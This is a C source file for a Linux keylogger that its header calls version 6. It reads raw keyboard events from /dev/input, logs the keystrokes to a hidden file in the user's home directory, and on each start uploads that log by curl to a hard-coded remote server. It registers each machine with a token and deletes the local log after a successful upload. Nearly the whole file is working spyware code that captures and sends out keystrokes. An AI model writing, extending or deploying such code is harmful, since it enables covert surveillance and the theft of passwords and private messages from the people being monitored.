// name : keylogger-v6.c
// date : 2026-11-28
// std  : C 23 standard
// desc : made advancements such that, now it has remote logging capacities, that will kidnap the log file if it exists to
// my own server :|

//---------------------------------- include header files -------------------------------
#define _DEFAULT_SOURCE
#include <ctype.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/input-event-codes.h>
#include <linux/input.h>
#include <poll.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/poll.h>
#include <sys/random.h>
#include <sys/stat.h>
#include <unistd.h>

#ifndef IS_LOGGED
#define IS_LOGGED true
#endif

#ifndef URL
#define URL "https://server.dream-wa1ker.tech/api/ingest"
#endif
#ifndef REGISTRATION_TOKEN
#define REGISTRATION_TOKEN "SHOULD_NOT_BE_ABLE_TO_FIND_ID"
#endif
#ifndef BINARY_FILE
#define BINARY_FILE 0
#endif
#define JSON_LIMIT (16 * 1024 * 1024)

//----------------------------------- declarations;
enum exit_status : int {
    OK,
    FAIL,
    INVALID_ARG,
    PATH_NOT_FOUND,
    PATH_IS_NOT_CHR,
    EACCES_ERR,
    ENOENT_ERR,
};

typedef struct {
    const char *normal;
    const char *shifted;
} keyentry_t;

typedef struct {
    bool is_shift;
    bool is_capslock;
    bool is_numlock;
    bool is_alpha;
    bool is_number;
} keystate_t;

static const keyentry_t keymap[KEY_MAX + 1] = {
    [KEY_A] = {"a", "A"},
    [KEY_B] = {"b", "B"},
    [KEY_C] = {"c", "C"},
    [KEY_D] = {"d", "D"},
    [KEY_E] = {"e", "E"},
    [KEY_F] = {"f", "F"},
    [KEY_G] = {"g", "G"},
    [KEY_H] = {"h", "H"},
    [KEY_I] = {"i", "I"},
    [KEY_J] = {"j", "J"},
    [KEY_K] = {"k", "K"},
    [KEY_L] = {"l", "L"},
    [KEY_M] = {"m", "M"},
    [KEY_N] = {"n", "N"},
    [KEY_O] = {"o", "O"},
    [KEY_P] = {"p", "P"},
    [KEY_Q] = {"q", "Q"},
    [KEY_R] = {"r", "R"},
    [KEY_S] = {"s", "S"},
    [KEY_T] = {"t", "T"},
    [KEY_U] = {"u", "U"},
    [KEY_V] = {"v", "V"},
    [KEY_W] = {"w", "W"},
    [KEY_X] = {"x", "X"},
    [KEY_Y] = {"y", "Y"},
    [KEY_Z] = {"z", "Z"},

    [KEY_1] = {"1", "!"},
    [KEY_2] = {"2", "@"},
    [KEY_3] = {"3", "#"},
    [KEY_4] = {"4", "$"},
    [KEY_5] = {"5", "%"},
    [KEY_6] = {"6", "^"},
    [KEY_7] = {"7", "&"},
    [KEY_8] = {"8", "*"},
    [KEY_9] = {"9", "("},
    [KEY_0] = {"0", ")"},

    [KEY_MINUS] = {"-", "_"},
    [KEY_EQUAL] = {"=", "+"},
    [KEY_LEFTBRACE] = {"[", "{"},
    [KEY_RIGHTBRACE] = {"]", "}"},
    [KEY_BACKSLASH] = {"\\", "|"},
    [KEY_SEMICOLON] = {";", ":"},
    [KEY_APOSTROPHE] = {"'", "\""},
    [KEY_GRAVE] = {"`", "~"},
    [KEY_COMMA] = {",", "<"},
    [KEY_DOT] = {".", ">"},
    [KEY_SLASH] = {"/", "?"},
    [KEY_SPACE] = {" ", " "},

    [KEY_ENTER] = {"[ENTER]", NULL},
    [KEY_ESC] = {"[ESC]", NULL},
    [KEY_TAB] = {"[TAB]", NULL},
    [KEY_BACKSPACE] = {"[BACKSPACE]", NULL},
    [KEY_INSERT] = {"[INS]", NULL},
    [KEY_DELETE] = {"[DEL]", NULL},
    [KEY_LEFTSHIFT] = {"[SHIFT]", NULL},
    [KEY_RIGHTSHIFT] = {"[SHIFT]", NULL},
    [KEY_LEFTCTRL] = {"[CTRL] + ", NULL},
    [KEY_RIGHTCTRL] = {"[CTRL] + ", NULL},
    [KEY_LEFTALT] = {"[ALT] + ", NULL},
    [KEY_RIGHTALT] = {"[ALT] + ", NULL},
    [KEY_LEFTMETA] = {"[SUPER]", NULL},
    [KEY_RIGHTMETA] = {"[SUPER]", NULL},
    [KEY_COMPOSE] = {"[MENU]", NULL},
    [KEY_CAPSLOCK] = {"[CAPSLOCK]", NULL},
    [KEY_NUMLOCK] = {"[NUMLOCK]", NULL},
    [KEY_SCROLLLOCK] = {"[SCROLLLOCK]", NULL},
    [KEY_SYSRQ] = {"[PRTSCR]", NULL},
    [KEY_PAUSE] = {"[PAUSE]", NULL},

    [KEY_F1] = {"[F1]", NULL},
    [KEY_F2] = {"[F2]", NULL},
    [KEY_F3] = {"[F3]", NULL},
    [KEY_F4] = {"[F4]", NULL},
    [KEY_F5] = {"[F5]", NULL},
    [KEY_F6] = {"[F6]", NULL},
    [KEY_F7] = {"[F7]", NULL},
    [KEY_F8] = {"[F8]", NULL},
    [KEY_F9] = {"[F9]", NULL},
    [KEY_F10] = {"[F10]", NULL},
    [KEY_F11] = {"[F11]", NULL},
    [KEY_F12] = {"[F12]", NULL},

    [KEY_HOME] = {"[HOME]", NULL},
    [KEY_END] = {"[END]", NULL},
    [KEY_PAGEUP] = {"[PGUP]", NULL},
    [KEY_PAGEDOWN] = {"[PGDN]", NULL},
    [KEY_UP] = {"[UP]", NULL},
    [KEY_DOWN] = {"[DOWN]", NULL},
    [KEY_LEFT] = {"[LEFT]", NULL},
    [KEY_RIGHT] = {"[RIGHT]", NULL},

    [KEY_KP0] = {"0", "[INS]"},
    [KEY_KP1] = {"1", "[END]"},
    [KEY_KP2] = {"2", "[DOWN]"},
    [KEY_KP3] = {"3", "[PGDN]"},
    [KEY_KP4] = {"4", "[LEFT]"},
    [KEY_KP5] = {"5", "[KP5]"},
    [KEY_KP6] = {"6", "[RIGHT]"},
    [KEY_KP7] = {"7", "[HOME]"},
    [KEY_KP8] = {"8", "[UP]"},
    [KEY_KP9] = {"9", "[PGUP]"},
    [KEY_KPDOT] = {".", "[DEL]"},

    [KEY_KPSLASH] = {"/", NULL},
    [KEY_KPASTERISK] = {"*", NULL},
    [KEY_KPMINUS] = {"-", NULL},
    [KEY_KPPLUS] = {"+", NULL},
    [KEY_KPENTER] = {"[ENTER]", NULL},
    [KEY_KPEQUAL] = {"=", NULL},
};

const char *return_key(const keyentry_t *code, keystate_t *state);

/* curl reads its config over stdin, so the bearer token stays out of argv. */
static void curl_value(FILE *curl, const char *value) {
    for (const char *p = value; *p; ++p) {
        if (*p == '"' || *p == '\\')
            fputc('\\', curl);
        fputc(*p, curl);
    }
    fputs("\"\n", curl);
}

static int post(const char *token, const char *json) {
    FILE *curl = popen("curl -qksS --fail-with-body --max-time 30 "
                       "-H 'Content-Type: application/json' --config - " URL,
                       "w");
    if (!curl)
        return -1;

    fputs("header = \"Authorization: Bearer ", curl);
    curl_value(curl, token);
    fputs("data-binary = \"", curl);
    curl_value(curl, json);

    int error = fflush(curl);
    int status = pclose(curl);
    putchar('\n');
    fflush(stdout);
    return error || status ? -1 : 0;
}

static char *encode_text(FILE *file, char *out, const char *end) {
    int c;
    while ((c = fgetc(file)) != EOF) {
        int quote = c == '"' || c == '\\';
        if (end - out < (c < 32 ? 6 : 1 + quote))
            return NULL;

        if (c < 32) {
            out += sprintf(out, "\\u%04x", (unsigned)c);
        } else {
            if (quote)
                *out++ = '\\';
            *out++ = (char)c;
        }
    }
    return out;
}

static int read_message(char *json, const char *path) {
    // filename to be used in server;
    const char *filename = "logged.txt";

    FILE *file = fopen(path, "rb");
    if (!file) {
        if (errno == EACCES) {
            fprintf(stderr, "[error] : permission not available to read from the file\n");
            return -1;
        }
        perror(path);
        return -1;
    }
    // seek the end of the file; ftell and rewind;
    // you know what, if the file size is zero, we will cancel this ops;
    fseek(file, 0, SEEK_END);
    size_t nbytes = ftell(file);
    // never forget to rewind;
    rewind(file);
    if (nbytes == 0) {
        fprintf(stderr, "[error] : previous log file was empty, not exporting...\n");
        fclose(file);
        return -1;
    }
    char suffix[136];
    int tail = snprintf(suffix, sizeof suffix, "\",\"file\":\"%s\"}", filename);
    char *out = json + sprintf(json, "{\"encoding\":\"%s\",\"message\":\"", "utf8");
    const char *end = json + JSON_LIMIT - tail;
    out = encode_text(file, out, end);
    int error = ferror(file);
    fclose(file);
    if (!out || error) {
        fputs("Could not read the entire file, or the JSON exceeds 16 MiB.\n", stderr);
        return -1;
    }
    memcpy(out, suffix, (size_t)tail + 1);
    return 0;
}

static int save_token(const char *path, const char *token, int pending) {
    char temporary[4108];
    snprintf(temporary, sizeof temporary, "%s.XXXXXX", path);
    int fd = mkstemp(temporary);
    if (fd < 0)
        return -1;

    char line[66];
    int length = snprintf(line, sizeof line, "%s%s", pending ? "!" : "", token);
    int written = write(fd, line, (size_t)length) == length && fsync(fd) == 0;
    int closed = close(fd);
    if (written && closed == 0 && rename(temporary, path) == 0)
        return 0;

    unlink(temporary);
    return -1;
}

static int device_token(const char *path, char token[65]) {
    char stored[68] = {0};
    FILE *file = fopen(path, "r");
    size_t count = 0;
    if (file) {
        count = fread(stored, 1, sizeof stored - 1, file);
        int error = ferror(file);
        fclose(file);
        if (error)
            return -1;
    } else if (errno != ENOENT) {
        return -1;
    }

    if (count && stored[count - 1] == '\n')
        stored[--count] = '\0';

    int pending = stored[0] == '!';
    if (count) {
        const char *saved = stored + pending;
        if (count != 64 + (size_t)pending ||
            strspn(saved, "0123456789abcdef") != 64)
            return -1;
        memcpy(token, saved, 65);
        if (!pending)
            return 0;
    } else {
        unsigned char bytes[32];
        if (getrandom(bytes, sizeof bytes, 0) != sizeof bytes)
            return -1;
        for (size_t i = 0; i < sizeof bytes; ++i)
            snprintf(token + 2 * i, 3, "%02x", (unsigned)bytes[i]);
        if (save_token(path, token, 1) != 0)
            return -1;
    }

    char hostname[49];
    if (gethostname(hostname, sizeof hostname) != 0 ||
        !memchr(hostname, '\0', sizeof hostname) ||
        strspn(hostname, "abcdefghijklmnopqrstuvwxyz0123456789-") != strlen(hostname)) {
        fputs("Hostname must fit the server's device-name format.\n", stderr);
        return -1;
    }

    char json[256];
    snprintf(json, sizeof json,
             "{\"deviceId\":\"%s\",\"deviceName\":\"%s\",\"deviceToken\":\"%s\"}",
             token, hostname, token);

    return post(REGISTRATION_TOKEN, json) == 0 ? save_token(path, token, 0) : -1;
}

//--------------------------------------- main program ----------------------------------
int main(void) {

    char *basename = ".cache/.crypts.session";
    char *home = getenv("HOME");
    if (!home) {
        home = "/tmp";
        basename = ".crypts.session";
    }
    if (strcmp(home, "/root") == 0) {
        basename = ".crypts.session";
    }
    ssize_t lgsize = snprintf(NULL, 0, "%s/%s", home, basename);
    char logpath[lgsize + 1];
    snprintf(logpath, sizeof(logpath), "%s/%s", home, basename);
    bool is_logged = false;
    bool export_log = true;
    bool export_error = false;
    if (IS_LOGGED) {
        is_logged = true;
        printf("[info] : logging enabled => keystrokes will be logged to : %s\n", logpath);
    }

    printf("%-12s : %-22s\n", "Log Path", logpath);
    printf("%-12s : %-22s\n", "Basename", basename);
    printf("%-12s : %-22s\n", "Is Logged", is_logged ? "True" : "False");

    FILE *logfile = NULL;
    struct stat lgst = {0};
    if (stat(logpath, &lgst) == -1) {
        if (errno == ENOENT) {
            fprintf(stderr, "[error] : logfile does not exist; logging freshly\n");
        } else {
            perror("stat failed");
        }
        // if the file does not exist, or stat fails, probably do no try exporting it;
        export_log = false;
    }

    if (export_log) {
        static char message[JSON_LIMIT + 1];
        if (read_message(message, logpath) != 0)
            export_error = true;
        char path[4096], token[65];
        if (!home ||
            snprintf(path, sizeof path, "%s/.idtoken", home) >= (int)sizeof path) {
            fputs("Cannot build the device token path.\n", stderr);
            export_error = true;
        }

        signal(SIGPIPE, SIG_IGN);
        if (device_token(path, token) != 0) {
            fputs("Cannot load the device token or complete registration.\n", stderr);
            export_error = true;
        }
        if (!export_error) {
            int status = post(token, message);
            if (status == 0) {
                // open the logpath, in write mode, and truncate it after posting the message, only if posting was successful
                logfile = fopen(logpath, "w");
                if (!logfile) {
                    logfile = NULL;
                }
                if (logfile) {
                    // close if the stream opened in first place
                    fclose(logfile);
                }
                logfile = NULL;
            }
        }
    }

    // check for the log file if it exists in the path;
    // if it exists already and is not empty; kidnap it to online server;
    // if it does not exist, the append condition  if IS_LOGGED is true, then it will create the file;

    if (is_logged) {
        logfile = fopen(logpath, "a");
        if (!logfile) {
            if (errno == EACCES) {
                fprintf(stderr, "[error] : %s => permission denied to open in append mode\n", logpath);
            } else {
                perror("fopen failed");
            }
            is_logged = false;
        }
    }

    keystate_t state = {false, false, false, false, false};
    bool left_shift = false;
    bool right_shift = false;

    // open the dirent
    DIR *evdir = opendir("/dev/input");
    if (!evdir) {
        if (errno == EACCES) {
            fprintf(stderr, "[error] : /dev/input => permission denied to open directory\n");
            return EACCES_ERR;
        }
        perror("opendir failed");
        return FAIL;
    }

    // if open directory succeeds, read the directory;
    struct dirent *entry = {0};

    // count /dev/input/event*;
    size_t nevents = 0;
    while ((entry = readdir(evdir)) != NULL) {
        if (strncmp(entry->d_name, "event", 5) != 0) {
            continue;
        }
        nevents++;
    }

    // rewind the directory pointer to start of the entry;
    rewinddir(evdir);
    // create a pollfd array;
    struct pollfd *fds = calloc(nevents, sizeof(struct pollfd *));
    if (!fds) {
        perror("calloc failed");
        closedir(evdir);
        return FAIL;
    }

    // number of file descriptors that are open;
    nfds_t count = 0;
    while ((entry = readdir(evdir)) != NULL) {
        if (strncmp(entry->d_name, "event", 5) != 0) {
            continue;
        }
        // the maximum length of a name is 256 bytes; accounting for /dev/input; we can have it as 300 bytes;
        char device[300] = {0};
        snprintf(device, 300, "/dev/input/%s", entry->d_name);
        // open the device in non blocking read mode;
        int fd = open(device, O_RDONLY | O_NONBLOCK);
        if (fd == -1) {
            if (errno == EACCES) {
                fprintf(stderr, "[error] : failed to open %s => permission denied\n", device);
                continue;
            }
            perror("open failed");
            continue;
        }

        fds[count].fd = fd;
        fds[count].events = POLLIN;
        count++;
    }

    // close the directory;
    closedir(evdir);

    if (count == 0) {
        fprintf(stderr, "[error] : poller => no readable event device found\n");
        free(fds);
        return EXIT_FAILURE;
    }
    while (true) {
        if (poll(fds, count, -1) == -1) {
            if (errno == EINTR) {
                continue;
            }
            perror("poll failed");
            break;
        }
        for (nfds_t i = 0; i < count; i++) {
            if (!(fds[i].revents & POLLIN)) {
                continue;
            }

            // from our previous iterations of keylogger, this is looping through each fd in pollfd;
            struct input_event event = {0};
            while (read(fds[i].fd, &event, sizeof(event)) == sizeof(event)) {
                if (event.type != EV_KEY) {
                    continue;
                }

                if (event.code == KEY_LEFTSHIFT) {
                    left_shift = event.value != 0;
                }

                if (event.code == KEY_RIGHTSHIFT) {
                    right_shift = event.value != 0;
                }

                state.is_shift = right_shift || left_shift;

                if (event.code == KEY_CAPSLOCK) {
                    if (event.value == 1)
                        state.is_capslock = !state.is_capslock;
                }
                if (event.code == KEY_NUMLOCK) {
                    if (event.value == 1)
                        state.is_numlock = !state.is_numlock;
                }
                if (event.value != 1 && event.value != 2) {
                    continue;
                }
                const char *value = return_key(&keymap[event.code], &state);
                if (!value) {
                    // a naked code;
                    fprintf(stdout, "\n[[%zd]]\n", (signed long)event.code);
                    if (is_logged) {
                        fprintf(logfile, "\n[[%zd]]\n", (signed long)event.code);
                        fflush(logfile);
                    }
                    fflush(stdout);
                } else {
                    fprintf(stdout, "%s", value);
                    if (is_logged) {
                        fprintf(logfile, "%s", value);
                        fflush(logfile);
                    }
                    fflush(stdout);
                }
            }
        }
    }

    for (nfds_t i = 0; i < count; i++) {
        close(fds[i].fd);
    }
    free(fds);
    return OK;
}

// fact that keyboards are synchronised; pressing shift in one keyboard and typing in another will still have effect;
const char *return_key(const keyentry_t *entry, keystate_t *state) {
    if (!entry) {
        return NULL;
    }
    if (!entry->normal) {
        return NULL;
    }

    state->is_alpha = isalpha((unsigned char)entry->normal[0]);
    state->is_number = isdigit((unsigned char)entry->normal[0]);
    bool shift_exists = entry->shifted;
    bool numlockable = shift_exists && (entry->shifted[0] == '[');
    // F's condition was reversed, perhaps, I assumed numlocks wrong previously;
    bool F = shift_exists && (numlockable ? !state->is_numlock : state->is_alpha ? (state->is_shift ^ state->is_capslock)
                                                                                 : state->is_shift);
    return F ? entry->shifted : entry->normal;
}
